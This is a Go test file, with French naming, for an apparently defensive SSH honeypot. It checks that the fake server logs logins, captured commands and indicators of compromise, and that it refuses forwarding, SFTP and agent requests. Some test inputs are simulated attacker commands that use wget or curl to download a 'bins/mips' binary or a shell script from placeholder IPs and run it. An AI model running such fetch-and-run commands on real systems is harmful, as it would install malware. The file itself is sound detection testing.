// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package sas

import (
	"bufio"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"io"
	"net"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"github.com/CyberMind-FR/secubox-deb/secubox-sas-telnet/internal/conf"
	"github.com/CyberMind-FR/secubox-deb/secubox-sas-telnet/internal/journal"
)

// banc : un serveur SSH du sas sur 127.0.0.1, seuil d'acceptation fixé à n essais.
type banc struct {
	s    *Serveur
	ln   net.Listener
	tp   *tampon
	fini chan struct{}
}

func nouveauBanc(t *testing.T, seuil int) *banc {
	t.Helper()
	cles, err := ChargerCles(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	c := conf.Defaut()
	c.Inactivite = 2 * time.Second
	c.DureeMax = 20 * time.Second
	s := Nouveau(c, "x", netip.Addr{})
	tp := &tampon{}
	s.Ouvrir = func(string) (io.WriteCloser, error) { return tp, nil }
	s.Pause = func(time.Duration) {}
	if seuil > 0 {
		s.essais[netip.MustParseAddr("127.0.0.1")] = &essai{seuil: seuil, vu: time.Now()}
	}
	ln, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	b := &banc{s: s, ln: ln, tp: tp, fini: make(chan struct{})}
	go func() {
		c, err := ln.Accept()
		if err == nil {
			s.ServirSSH(c, cles)
		}
		close(b.fini)
	}()
	t.Cleanup(func() { ln.Close() })
	return b
}

func (b *banc) evenements(t *testing.T) []journal.Evenement {
	t.Helper()
	select {
	case <-b.fini:
	case <-time.After(15 * time.Second):
		t.Fatal("session SSH non terminée")
	}
	var ev []journal.Evenement
	sc := bufio.NewScanner(strings.NewReader(b.tp.b.String()))
	for sc.Scan() {
		var e journal.Evenement
		if err := json.Unmarshal(sc.Bytes(), &e); err != nil {
			t.Fatalf("JSONL invalide : %v", err)
		}
		ev = append(ev, e)
	}
	return ev
}

func client(t *testing.T, b *banc, auth ...ssh.AuthMethod) (*ssh.Client, error) {
	t.Helper()
	return ssh.Dial("tcp4", b.ln.Addr().String(), &ssh.ClientConfig{User: "root", Auth: auth,
		HostKeyCallback: ssh.InsecureIgnoreHostKey(), Timeout: 5 * time.Second})
}

func types(ev []journal.Evenement, typ string) []journal.Evenement {
	var out []journal.Evenement
	for _, e := range ev {
		if e.Type == typ {
			out = append(out, e)
		}
	}
	return out
}

func TestSSHExecCapte(t *testing.T) {
	b := nouveauBanc(t, 1)
	cl, err := client(t, b, ssh.Password("admin"))
	if err != nil {
		t.Fatal(err)
	}
	se, err := cl.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	out, err := se.Output("cd /tmp; cat > x.sh <<'EOF'\nwget http://203.0.113.9/bins/mips -O m\nEOF\nsh x.sh; uname -m")
	if err != nil {
		t.Fatalf("exec : %v (%q)", err, out)
	}
	cl.Close()
	ev := b.evenements(t)
	if ev[0].Type != "debut" || ev[0].Protocole != "ssh" {
		t.Fatalf("début : %+v", ev[0])
	}
	l := types(ev, "login")
	if len(l) != 1 || !l[0].Accepte || l[0].Methode != "password" || l[0].MotDePasse != "admin" || !strings.HasPrefix(l[0].Client, "SSH-2.0-Go") {
		t.Fatalf("login : %+v", l)
	}
	url := false
	for _, e := range types(ev, "commande") {
		for _, i := range e.IoC {
			url = url || strings.Contains(i.Valeur, "203.0.113.9/bins/mips")
		}
	}
	if !url {
		t.Fatalf("URL du document en ligne non relevée : %+v", types(ev, "commande"))
	}
	if f := ev[len(ev)-1]; f.Type != "fin" || f.Motif != "exec" {
		t.Fatalf("fin : %+v", f)
	}
}

func TestSSHCleRefuseeEtNotee(t *testing.T) {
	b := nouveauBanc(t, 1)
	_, pk, _ := ed25519.GenerateKey(rand.Reader)
	sg, _ := ssh.NewSignerFromKey(pk)
	_, err := client(t, b, ssh.PublicKeys(sg))
	if err == nil {
		t.Fatal("clé publique acceptée")
	}
	ev := b.evenements(t)
	l := types(ev, "login")
	if len(l) == 0 || l[0].Methode != "publickey" || l[0].Accepte || !strings.HasPrefix(l[0].Cle, "ssh-ed25519 SHA256:") {
		t.Fatalf("%+v", l)
	}
}

func TestSSHMotDePasseRefuseAvantSeuil(t *testing.T) {
	b := nouveauBanc(t, 3)
	_, err := client(t, b, ssh.Password("x"))
	if err == nil {
		t.Fatal("accepté avant le seuil")
	}
	ev := b.evenements(t)
	if f := ev[len(ev)-1]; f.Motif != "login_refuse" {
		t.Fatalf("%+v", f)
	}
}

func TestSSHRefusForwardingSftpAgent(t *testing.T) {
	b := nouveauBanc(t, 1)
	cl, err := client(t, b, ssh.Password("root"))
	if err != nil {
		t.Fatal(err)
	}
	if _, err := cl.Dial("tcp", "198.51.100.7:25"); err == nil {
		t.Fatal("direct-tcpip accepté")
	}
	if ok, _, _ := cl.SendRequest("tcpip-forward", true, ssh.Marshal(struct {
		A string
		P uint32
	}{"0.0.0.0", 8080})); ok {
		t.Fatal("tcpip-forward accepté")
	}
	se, err := cl.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	if ok, _ := se.SendRequest("auth-agent-req@openssh.com", true, nil); ok {
		t.Fatal("agent accepté")
	}
	if err := se.RequestSubsystem("sftp"); err == nil {
		t.Fatal("sftp accepté")
	}
	if _, err := cl.NewSession(); err == nil {
		t.Fatal("seconde session acceptée")
	}
	cl.Close()
	ev := b.evenements(t)
	vus := map[string]string{}
	for _, e := range types(ev, "refus") {
		vus[e.Motif] = e.Commande
	}
	for _, m := range []string{"direct-tcpip", "tcpip-forward", "auth-agent-req@openssh.com", "subsystem", "session_supplementaire"} {
		if _, ok := vus[m]; !ok {
			t.Errorf("refus non consigné : %s (%v)", m, vus)
		}
	}
	if vus["direct-tcpip"] != "198.51.100.7:25" || vus["subsystem"] != "sftp" {
		t.Fatalf("%v", vus)
	}
	for _, e := range ev {
		if len(e.IoC) > 0 {
			t.Fatalf("une redirection refusée ne devient jamais un indicateur : %+v", e)
		}
	}
}

func TestSSHShellPty(t *testing.T) {
	b := nouveauBanc(t, 1)
	cl, err := client(t, b, ssh.KeyboardInteractive(func(u, i string, q []string, e []bool) ([]string, error) {
		return []string{"1234"}, nil
	}))
	if err != nil {
		t.Fatal(err)
	}
	se, _ := cl.NewSession()
	if err := se.RequestPty("xterm", 24, 80, ssh.TerminalModes{}); err != nil {
		t.Fatal(err)
	}
	in, _ := se.StdinPipe()
	out, _ := se.StdoutPipe()
	if err := se.Shell(); err != nil {
		t.Fatal(err)
	}
	go func() { _, _ = in.Write([]byte("echo bonjour\rexit\r")) }()
	tout, _ := io.ReadAll(out)
	cl.Close()
	if !strings.Contains(string(tout), "echo bonjour\r\nbonjour\r\n") {
		t.Fatalf("écho ou sortie : %q", tout)
	}
	ev := b.evenements(t)
	if l := types(ev, "login"); len(l) != 1 || l[0].Methode != "keyboard-interactive" || l[0].MotDePasse != "1234" {
		t.Fatalf("%+v", l)
	}
	if f := ev[len(ev)-1]; f.Motif != "sortie" {
		t.Fatalf("%+v", f)
	}
}

func TestSSHPoigneeBornee(t *testing.T) {
	ancien := DelaiPoignee
	DelaiPoignee = 300 * time.Millisecond
	defer func() { DelaiPoignee = ancien }()
	b := nouveauBanc(t, 1)
	c, err := net.Dial("tcp4", b.ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	_, _ = c.Write([]byte("SSH-2.0-lent\r\n")) // puis plus rien
	select {
	case <-b.fini:
	case <-time.After(5 * time.Second):
		t.Fatal("poignée de main non bornée")
	}
}

func TestSSHSondeMuetteSansFichier(t *testing.T) {
	b := nouveauBanc(t, 1)
	c, err := net.Dial("tcp4", b.ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	buf := make([]byte, 64)
	n, _ := c.Read(buf)
	c.Close()
	if !strings.HasPrefix(string(buf[:n]), VersionSSH) {
		t.Fatalf("bannière : %q", buf[:n])
	}
	<-b.fini
	if b.tp.b.Len() != 0 {
		t.Fatalf("une sonde muette a laissé une capture : %q", b.tp.b.String())
	}
}

func TestChargerClesStables(t *testing.T) {
	d := t.TempDir()
	a, err := ChargerCles(d)
	if err != nil || len(a) != 2 {
		t.Fatal(err)
	}
	z, err := ChargerCles(d)
	if err != nil || string(z[0].PublicKey().Marshal()) != string(a[0].PublicKey().Marshal()) {
		t.Fatal("clé régénérée au second démarrage")
	}
	st, _ := os.Stat(filepath.Join(d, cleEd25519))
	if st.Mode().Perm() != 0o600 {
		t.Fatalf("mode %v", st.Mode())
	}
	e := t.TempDir()
	if err := os.Symlink("/etc/hostname", filepath.Join(e, cleEd25519)); err != nil {
		t.Fatal(err)
	}
	if _, err := ChargerCles(e); err == nil {
		t.Fatal("lien symbolique suivi")
	}
}

func TestSSHPlafondPropre(t *testing.T) {
	s := Nouveau(conf.Defaut(), "", netip.Addr{})
	for i := 0; i < MaxSessionsSSH; i++ {
		if !s.prendreSSH() {
			t.Fatal("plafond SSH atteint trop tôt")
		}
	}
	if s.prendreSSH() {
		t.Fatal("plafond SSH non tenu")
	}
	s.rendreSSH()
	if !s.prendreSSH() {
		t.Fatal("place SSH non rendue")
	}
}

func TestSSHDocumentOuvertCapte(t *testing.T) {
	b := nouveauBanc(t, 1)
	cl, err := client(t, b, ssh.Password("root"))
	if err != nil {
		t.Fatal(err)
	}
	se, _ := cl.NewSession()
	_, _ = se.Output("cat > /tmp/s <<EOF\ncurl -O http://198.51.100.3/b.sh")
	cl.Close()
	vu := false
	for _, e := range types(b.evenements(t), "commande") {
		vu = vu || strings.Contains(e.Commande, "fin implicite")
	}
	if !vu {
		t.Fatal("document en ligne ouvert perdu")
	}
}

func TestClePermissiveRefusee(t *testing.T) {
	d := t.TempDir()
	if _, err := ChargerCles(d); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(filepath.Join(d, cleEd25519), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := ChargerCles(d); err == nil {
		t.Fatal("clé lisible par d'autres acceptée")
	}
}
